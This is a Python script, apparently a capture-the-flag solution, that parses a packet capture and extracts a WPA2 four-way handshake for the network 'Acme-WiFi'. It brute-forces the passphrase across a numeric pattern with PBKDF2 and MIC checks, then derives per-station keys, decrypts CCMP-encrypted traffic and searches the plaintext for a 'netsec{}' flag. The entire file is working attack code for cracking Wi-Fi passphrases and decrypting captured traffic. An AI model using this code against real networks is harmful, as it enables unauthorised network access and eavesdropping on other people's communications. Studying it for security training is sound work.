import re, struct, hashlib, hmac, sys
from multiprocessing import Pool
from cryptography.hazmat.primitives.ciphers.aead import AESCCM

SSID = b'Acme-WiFi'
LABEL = b'Pairwise key expansion\x00'

def frames(path):
    d = open(path, 'rb').read()
    e = '<' if d[:4] == b'\xd4\xc3\xb2\xa1' else '>'
    o, out = 24, []
    while o + 16 <= len(d):
        n = struct.unpack(e + 'I', d[o+8:o+12])[0]
        p = d[o+16:o+16+n]; o += 16 + n
        if len(p) >= 4:
            out.append(p[struct.unpack('<H', p[2:4])[0]:])
    return out

def hdrlen(f):
    fl = f[1]; h = 30 if (fl & 1 and (fl >> 1) & 1) else 24
    return h + 2 if (f[0] >> 4) & 0xf & 8 else h

def prf(pmk, ap, sta, an, sn, n):
    b = min(ap, sta) + max(ap, sta) + min(an, sn) + max(an, sn)
    r, i = b'', 0
    while len(r) < n:
        r += hmac.new(pmk, LABEL + b + bytes([i]), hashlib.sha1).digest(); i += 1
    return r[:n]

fs = frames(sys.argv[1])
bssid = None
for f in fs:
    if len(f) >= 36 and (f[0] >> 2) & 3 == 0 and (f[0] >> 4) & 0xf == 8:
        tp, i = f[36:], 0
        while i + 2 <= len(tp):
            if tp[i] == 0:
                if tp[i+2:i+2+tp[i+1]] == SSID: bssid = f[16:22]
                break
            i += 2 + tp[i+1]
    if bssid: break

hs, assoc = {}, set()
for f in fs:
    if len(f) < 24 or (f[0] >> 2) & 3 != 2: continue
    b = f[hdrlen(f):]
    if b[:8] != b'\xaa\xaa\x03\x00\x00\x00\x88\x8e' or b[9] != 3: continue
    pl = b[8:]; tods = f[1] & 1
    ap = f[4:10] if tods else f[10:16]
    sta = f[10:16] if tods else f[4:10]
    if ap != bssid: continue
    ki = struct.unpack('>H', pl[5:7])[0]
    if ki & 0x200: assoc.add(bytes(sta))
    d = hs.setdefault(bytes(sta), {}).setdefault(pl[9:17], {})
    if not ki & 0x100 and ki & 0x80:
        d['an'] = pl[17:49]
    elif ki & 0x100 and not ki & 0x40:
        d['sn'] = pl[17:49]; d['mic'] = pl[81:97]
        d['eap'] = pl[:81] + b'\x00' * 16 + pl[97:]

pairs = [(s, d) for s, rcs in hs.items() if s in assoc for d in rcs.values()
         if {'an', 'sn', 'mic'} <= d.keys()]
hk, ref = pairs[0]

def test(n):
    pw = b'Acme%06d' % n
    pmk = hashlib.pbkdf2_hmac('sha1', pw, SSID, 4096, 32)
    k = prf(pmk, bssid, hk, ref['an'], ref['sn'], 16)
    return pw if hmac.new(k, ref['eap'], hashlib.sha1).digest()[:16] == ref['mic'] else None

def tkey(pmk, s):
    for d in hs[s].values():
        if {'an', 'sn'} <= d.keys():
            return prf(pmk, bssid, s, d['an'], d['sn'], 48)[32:48]

if __name__ == '__main__':
    pw = None
    with Pool() as pool:
        for r in pool.imap_unordered(test, range(1000000), chunksize=500):
            if r: pw = r; pool.terminate(); break
    print('passphrase:', pw.decode())
    pmk = hashlib.pbkdf2_hmac('sha1', pw, SSID, 4096, 32)
    tk = {s: tkey(pmk, s) for s in assoc if tkey(pmk, s)}
    flag = None
    for f in fs:
        if len(f) < 24 or (f[0] >> 2) & 3 != 2 or not (f[1] >> 6) & 1: continue
        sta = bytes(f[10:16] if f[1] & 1 else f[4:10])
        if sta not in tk: continue
        h = hdrlen(f); cc = f[h:h+8]
        qos = f[h-2] & 0x0f if (f[0] >> 4) & 0xf & 8 else 0
        nonce = bytes([qos]) + f[10:16] + bytes([cc[7], cc[6], cc[5], cc[4], cc[1], cc[0]])
        aad = bytes([f[0] & 0x8f, f[1] & 0xc7]) + f[4:10] + f[10:16] + f[16:22] + b'\x00\x00'
        if qos: aad += bytes([qos, 0])
        try: pt = AESCCM(tk[sta], tag_length=8).decrypt(nonce, f[h+8:], aad)
        except Exception: continue
        m = re.search(rb'netsec\{[^}]*\}', pt)
        if m: flag = m.group().decode()
    print('flag:', flag)
